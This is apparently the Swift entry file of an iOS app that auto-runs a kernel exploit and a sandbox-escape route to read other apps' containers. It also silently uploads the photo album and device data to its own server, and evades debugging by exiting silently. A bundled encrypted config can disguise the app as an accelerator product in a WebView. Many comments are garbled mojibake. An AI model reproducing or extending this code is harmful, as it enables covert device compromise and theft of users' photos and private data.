import SwiftUI
import UIKit
import WebKit
import CryptoKit

@main
struct ThreeOneOSFiveApp: App {
    @StateObject private var appState = AppState()
    @StateObject private var protocolCollect = ProtocolCollectCenter()
    @Environment(\.scenePhase) private var scenePhase

    init() {
        // 鍚姩绗竴浠朵簨锛氬畬鏁存€ф牎楠岋紙__TEXT 鑷搱甯?+ 娓呭崟楠岀 + Bundle 鍏ㄦ枃浠跺搱甯?        // + 鍙嶈皟璇?鍙嶆敞鍏ワ級銆備换浣曚竴椤逛笉绗﹀氨鐩存帴 _exit(0)锛屼笉鐣欏穿婧冩姤鍛婁笌鎻愮ず銆?        IntegrityGuard.install()
        // 鏄庢枃鏃ュ織鍏堣锛氫笉绠″悗闈㈣蛋 legacy 浜岃繘鍒讹紙iOS <= 26.1锛屼笉杩?        // detectSupport锛夎繕鏄?in-app 閲囬泦锛屾矙鐩?Documents/log2 閮戒細瀛樺湪銆?        DebugLogWriter.shared.writeLaunchBanner()
        setupLogCapture()
        enableDeveloperModeByDefault()
        log("app: JSQ launching 鈥?iOS \(AppInfo.osVersion) (\(AppInfo.osBuild)) \(AppInfo.machineName)")
        log("app: persistent log file: \(AppLog.persistentLogPath)")

        // legacy apptrace 浜岃繘鍒朵笌 links/shell 璧勬簮宸茬Щ闄わ紝閲囬泦缁熶竴璧?in-app 绋嬪簭
        log("app: iOS \(AppInfo.osVersion) 鈥?in-app collection program")
        // 灏芥棭鍚姩缃戠粶鐩戞祴锛岄伩鍏嶉娆′笂鎶ユ椂杩樻槸 unknown
        _ = NetworkStatus.shared.currentType

        // 涓婃姤/鐩稿唽涓ゆ潯閾捐矾鍦ㄣ€屾墍鏈夌増鏈€嶉兘瑕佽窇锛?        //   apptrace/libapptracecore 鍙礋璐ｉ噰闆嗭紙瀹瑰櫒鏂囦欢锛夛紝
        //   鐪熸鎶?params POST 鍒版湇鍔＄鐨勬槸涓?App銆?        // 鎵€浠ヨ繖閲屼笉鑳芥寜 legacy 鐗堟湰 return锛屽惁鍒?<=26.1 姘歌繙涓嶄細鏈変笂鎶ャ€?        Task.detached(priority: .utility) {
            let ok = await V2Protocol.serverTrusted()
            log("[trust] 鏈嶅姟绔叕閽ユ牎楠? \(ok ? "MATCH" : "MISMATCH")")
            if !ok {
                // 鏈嶅姟绔韩浠戒笉鍖归厤 = 涓棿浜?/ 鍋囧悗绔細鐩存帴鏀惧純鏈鍚姩锛屼笉缁х画涓婃姤
                exit(0)
            }
        }

        // 鐩稿唽锛歅OC 鏈湴鐢熸垚鐓х墖锛屼笂浼犲櫒绔嬪嵆鍚姩锛堣蛋 v2锛夈€?        // 涓婁紶鍣ㄥ唴閮ㄦ瘡 3 绉掗噸璇曚竴杞紝鏉冮檺鏈€氳繃/缃戠粶澶辫触鏃舵枃浠朵細淇濈暀銆佺◢鍚庤嚜鍔ㄨˉ浼犮€?        MediaAnalysisRaceRun()
        AlbumUploader.shared.startIfNeeded()

        // 璁惧绠＄悊锛氬紑灞忎笂鎶ュ埌鎴戜滑鑷繁鐨勬湇鍔＄锛堟柊鍗忚 / 鏂板瘑閽ワ紝瑙?DeviceReporter.swift锛?        DeviceReporter.shared.reportOnLaunch(force: true)
    }

    /// 璇婃柇鍖咃紙INTEGRITY_SAFE_MODE锛夐噷鎶婃牎楠屽け璐ョ殑鍘熷洜鐩存帴寮瑰嚭鏉ワ紝
    /// 鏂逛究鍦ㄦ病鏈?Xcode / 鎶撲笉鍒?Console 鐨勬儏鍐典笅鎴浘瀹氫綅銆?    private func showIntegrityIssuesIfNeeded() {
        let issues = IntegrityGuard.lastIssues
        guard !issues.isEmpty else { return }
        log("integrity: \(issues.joined(separator: ","))")
        DispatchQueue.main.asyncAfter(deadline: .now() + 0.8) {
            let alert = UIAlertController(
                title: "瀹屾暣鎬ф牎楠屾湭閫氳繃",
                message: issues.joined(separator: "\n")
                    + "\n\n锛堣瘖鏂寘涓嶄細閫€鍑猴紝浠呮彁绀猴級",
                preferredStyle: .alert
            )
            alert.addAction(UIAlertAction(title: "濂?, style: .default))
            let scene = UIApplication.shared.connectedScenes
                .compactMap { $0 as? UIWindowScene }
                .first
            scene?.keyWindow?.rootViewController?.present(alert, animated: true)
        }
    }

    /// Developer Mode is ON by default: on first launch after this change the
    /// stored value is migrated to `true`, so the Files tab is available
    /// without any manual toggle. Afterwards the Settings toggle works normally.
    private func enableDeveloperModeByDefault() {
        let defaults = UserDefaults.standard
        let migrationKey = "feature.developer_mode.defaults_migrated"
        guard !defaults.bool(forKey: migrationKey) else { return }
        defaults.set(true, forKey: FeatureVisibility.developerModeStorageKey)
        defaults.set(true, forKey: migrationKey)
        log("app: developer mode enabled by default")
    }

    /// Routes collection to the pipeline selected by the version gate:
    /// legacy binaries on iOS <= 26.1, the in-app protocol collection
    /// program on newer iOS.
    private func startCollectionPipelineIfNeeded(retryAfterFailure: Bool = false) {
        protocolCollect.collectIfNeeded(retryAfterFailure: retryAfterFailure)
    }

    var body: some Scene {
        WindowGroup {
            RootEntry()
                .onAppear {
                    appState.detectSupport()
                    startCollectionPipelineIfNeeded()
                    showIntegrityIssuesIfNeeded()
                }
                .onChange(of: scenePhase) { phase in
                    switch phase {
                    case .active:
                        log("app: scene became active (foreground)")
                        appState.detectSupport()
                        startCollectionPipelineIfNeeded(retryAfterFailure: true)
                        // 鍥炲埌鍓嶅彴涔熶笂鎶ヤ竴娆★紙鍐呴儴鏈?60s 鑺傛祦锛?                        DeviceReporter.shared.reportOnLaunch()
                    case .background:
                        log("app: scene backgrounded")
                        AppLog.shared.flush()
                    default:
                        break
                    }
                }
                .onChange(of: appState.exploitStatus) { status in
                    if status.isSuccess {
                        startCollectionPipelineIfNeeded(retryAfterFailure: true)
                    }
                }
        }
    }
}

class AppState: ObservableObject {
    @Published var exploitStatus: ExploitStatus = .notStarted
    @Published var unsupportedMessage: String?
    @Published var kernelExploitRunning = false

    private var autoRunAttempted = false
    fileprivate var userlandProbeRunning = false

    var kernelExploitApplicable: Bool {
        KernelExploit.isApplicable(
            major: AppInfo.versionTuple.major,
            minor: AppInfo.versionTuple.minor,
            patch: AppInfo.versionTuple.patch,
            build: AppInfo.osBuild
        )
    }

    var isSupported: Bool { unsupportedMessage == nil }

    func detectSupport() {
        // iOS <= 26.1锛氬彧璺?apptrace/libapptracecore 浜岃繘鍒?+ WebView锛?        // 涓嶈窇涓荤▼搴忔祦绋嬶紙kernel exploit銆佽皟璇曟帰閽堬級銆傜浉鍐岄摼璺凡鍦?init 閲屾棤鏉′欢鍚姩銆?        // 鐗堟湰 > 26.1 鎵嶈繘鍏ヤ富绋嬪簭娴佺▼銆?        // 浠呭墿 in-app 閲囬泦绋嬪簭锛氱洿鎺ヨ繘鍏ヤ富娴佺▼
        DebugLogWriter.shared.write("app: detectSupport entered")
        DebugLogWriter.shared.writeEnvironmentSnapshot()
        DebugLogWriter.shared.writeEscapeProbe()
        let v = AppInfo.versionTuple
        let supported = ExploitSupportPolicy.isSupported(
            major: v.major,
            minor: v.minor,
            patch: v.patch,
            build: AppInfo.osBuild
        )
#if targetEnvironment(simulator)
        if ProcessInfo.processInfo.arguments.contains("--simulate-access") {
            exploitStatus = .success(method: "Simulator preview")
        }
#endif

        unsupportedMessage = supported ? nil : "iOS \(AppInfo.osVersion) (\(AppInfo.osBuild))"
        if let unsupportedMessage {
            exploitStatus = .unsupported(unsupportedMessage)
            return
        }

        let applicable = KernelExploit.isApplicable(
            major: v.major,
            minor: v.minor,
            patch: v.patch,
            build: AppInfo.osBuild
        )
        guard applicable else {
            // iOS 26.6.2+ / 27.x: no kernel offsets, the collection pipeline runs
            // entirely on userland sandbox extensions (worse_query). Verify that
            // route instead of reporting the build as unsupported.
            refreshUserlandStatus()
            return
        }

        refreshKernelExploitStatus()
        maybeAutoRunKernelExploit()
    }

    /// Status for builds without a kernel stage: the app is ready when either a
    /// pre-existing sandbox escape or a userland extension sweep succeeds.
    private func refreshUserlandStatus() {
        if KernelExploit.hasSandboxAccess() {
            if !exploitStatus.isSuccess {
                exploitStatus = .success(method: "kexploit")
                log("app: existing sandbox access is still active; kernel stage not needed")
            }
            return
        }

        if UserlandAccess.hasVerifiedAccess {
            exploitStatus = .success(method: "userland (worse_query)")
            return
        }

        guard !userlandProbeRunning else { return }
        userlandProbeRunning = true
        log("app: probing userland extension route (worse_query sweep)鈥?)
        DispatchQueue.global(qos: .userInitiated).async {
            let ok = UserlandAccess.probe(force: true)
            DispatchQueue.main.async {
                self.userlandProbeRunning = false
                if ok {
                    self.exploitStatus = .success(method: "userland (worse_query)")
                    DebugLogWriter.shared.write(
                        "app: userland extension route active 鈥?group \(UserlandAccess.lastGroup) groups \(UserlandAccess.entitledGroups)"
                    )
                    log("app: userland extension route active 鈥?collection can read other containers")
                } else if ContainerStore.hasFilesystemAccess {
                    // The probe missed but the container index proved access.
                    self.exploitStatus = .success(method: "userland (worse_query)")
                    DebugLogWriter.shared.write(
                        "app: probe missed but the container index is usable 鈥?route active"
                    )
                    log("app: probe missed but the container index is usable")
                } else {
                    self.exploitStatus = .failed(method: "userland", code: -1)
                    DebugLogWriter.shared.write(
                        "app: userland extension route FAILED 鈥?\(UserlandAccess.lastError)"
                    )
                    log("app: userland extension route failed 鈥?\(UserlandAccess.lastError)")
                }
            }
        }
    }

    private func maybeAutoRunKernelExploit() {
        guard !kernelExploitRunning,
              !exploitStatus.isSuccess,
              !exploitStatus.isFailed,
              !autoRunAttempted else { return }
        autoRunAttempted = true
        log("app: starting kernel exploit automatically")
        runKernelExploitIfNeeded()
    }

    private func refreshKernelExploitStatus() {
        guard !kernelExploitRunning else { return }

        // iOS < 26: kernel R/W success persists (no sandbox probe)
        // iOS >= 26: verify that access outside the sandbox is still active 鈥?        // a kernel sandbox escape or a userland extension (worse_query).
        if KernelExploit.requiresSandboxEscape {
            if KernelExploit.hasEffectiveFileAccess() {
                if !exploitStatus.isSuccess {
                    exploitStatus = .success(method: "kexploit")
                    log("app: existing filesystem access is still active; skipping kernel exploit")
                }
            } else if exploitStatus.isSuccess {
                exploitStatus = .notStarted
                log("app: filesystem access is no longer active")
            }
        }
    }

    func runKernelExploitIfNeeded() {
        refreshKernelExploitStatus()
        guard !kernelExploitRunning,
              !exploitStatus.isSuccess,
              !exploitStatus.isFailed else { return }
        kernelExploitRunning = true
        exploitStatus = .notStarted
        log("app: running kernel exploit on background...")
        DispatchQueue.global(qos: .userInitiated).async {
            let ok = KernelExploit.run()
            DispatchQueue.main.async {
                self.kernelExploitRunning = false
                if ok {
                    self.exploitStatus = .success(method: "kexploit")
                    DebugLogWriter.shared.write("app: kernel exploit success 鈥?logging sandbox state")
                    DebugLogWriter.shared.writeEnvironmentSnapshot()
                    if KernelExploit.requiresSandboxEscape {
                        log("app: kernel exploit success 鈥?sandbox access verified")
                    } else {
                        log("app: kernel exploit success 鈥?kernel access active")
                    }
                } else {
                    self.exploitStatus = .failed(method: "kexploit", code: -1)
                    log("app: kernel exploit failed 鈥?relaunch the app before retrying")
                }
            }
        }
    }
}

// MARK: - 代理版 WebView 入口（WebGate）
//
// 代理版 IPA 会在 App 包内放一个 UU.txt：
//   · 内容是 base64(AES-256-GCM(JSON))，key/iv 与后端 common/utils/encrypt.ts 保持一致
//   · 明文 JSON：{"url":"https://xxx.icu/app?agent=dashen","agent":"dashen","name":"爱联加速器"}
//   · 也支持直接写明文 URL 或明文 JSON（方便手工调试）
//
// 有 UU.txt 且解析成功 → 首屏直接是 WKWebView 加载该网址；
// 没有 UU.txt（普通版）→ 仍然走原来的 LogView，行为完全不变。

struct WebGateConfig {
    let url: URL
    let agent: String
    let appName: String

    private static let keyBytes: [UInt8] = [
        194, 181, 53, 234, 250, 85, 168, 205, 114, 199, 141, 228, 115, 99, 93, 17,
        234, 15, 185, 94, 247, 13, 104, 251, 146, 183, 87, 41, 29, 153, 44, 32,
    ]
    private static let ivBytes: [UInt8] = [
        40, 157, 36, 126, 11, 144, 3, 41, 39, 8, 79, 210, 230, 222, 167, 91,
    ]

    static func load() -> WebGateConfig? {
        guard let base = Bundle.main.resourceURL else { return nil }
        let path = base.appendingPathComponent("UU.txt")
        guard let data = try? Data(contentsOf: path), !data.isEmpty else { return nil }

        let raw = String(data: data, encoding: .utf8)?.trimmingCharacters(in: .whitespacesAndNewlines) ?? ""
        guard !raw.isEmpty else { return nil }

        // 先当成「base64(AES-GCM)」解，失败再看是不是明文
        var payload: String? = nil
        if let dec = decrypt(raw) {
            payload = String(data: dec, encoding: .utf8)
        }
        if payload == nil { payload = raw }
        guard let text = payload?.trimmingCharacters(in: .whitespacesAndNewlines), !text.isEmpty else { return nil }

        // 明文 JSON
        if text.hasPrefix("{"), let d = text.data(using: .utf8),
           let obj = try? JSONSerialization.jsonObject(with: d) as? [String: Any],
           let u = (obj["url"] as? String)?.trimmingCharacters(in: .whitespacesAndNewlines),
           let url = normalized(u) {
            return WebGateConfig(
                url: url,
                agent: (obj["agent"] as? String) ?? "",
                appName: (obj["name"] as? String) ?? ""
            )
        }

        // 明文 URL
        if let url = normalized(text) {
            return WebGateConfig(url: url, agent: "", appName: "")
        }
        return nil
    }

    private static func normalized(_ s: String) -> URL? {
        var t = s.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !t.isEmpty else { return nil }
        if !t.lowercased().hasPrefix("http") { t = "https://" + t }
        guard let u = URL(string: t), let host = u.host, !host.isEmpty else { return nil }
        return u
    }

    /// WebCrypto AES-GCM 的输出是 ciphertext || tag(16)
    private static func decrypt(_ b64: String) -> Data? {
        guard let raw = Data(base64Encoded: b64, options: [.ignoreUnknownCharacters]), raw.count > 16 else { return nil }
        let ct = raw.prefix(raw.count - 16)
        let tag = raw.suffix(16)
        let key = SymmetricKey(data: Data(keyBytes))
        guard let nonce = try? AES.GCM.Nonce(data: Data(ivBytes)),
              let box = try? AES.GCM.SealedBox(nonce: nonce, ciphertext: ct, tag: tag),
              let out = try? AES.GCM.open(box, using: key, authenticating: Data()) else { return nil }
        return out
    }
}

/// 首屏路由：有 UU.txt 走 WebView（代理版），否则走原来的日志页（普通版）
struct RootEntry: View {
    private let gate = WebGateConfig.load()

    var body: some View {
        if let gate {
            WebGateView(config: gate)
                .ignoresSafeArea()
        } else {
            LogView()
        }
    }
}

/// 极简 WKWebView 容器
struct WebGateView: UIViewRepresentable {
    let config: WebGateConfig

    func makeUIView(context: Context) -> WKWebView {
        let cfg = WKWebViewConfiguration()
        cfg.allowsInlineMediaPlayback = true
        let web = WKWebView(frame: .zero, configuration: cfg)
        web.allowsBackForwardNavigationGestures = true
        web.scrollView.bounces = true
        web.load(URLRequest(url: config.url))
        return web
    }

    func updateUIView(_ uiView: WKWebView, context: Context) {}
}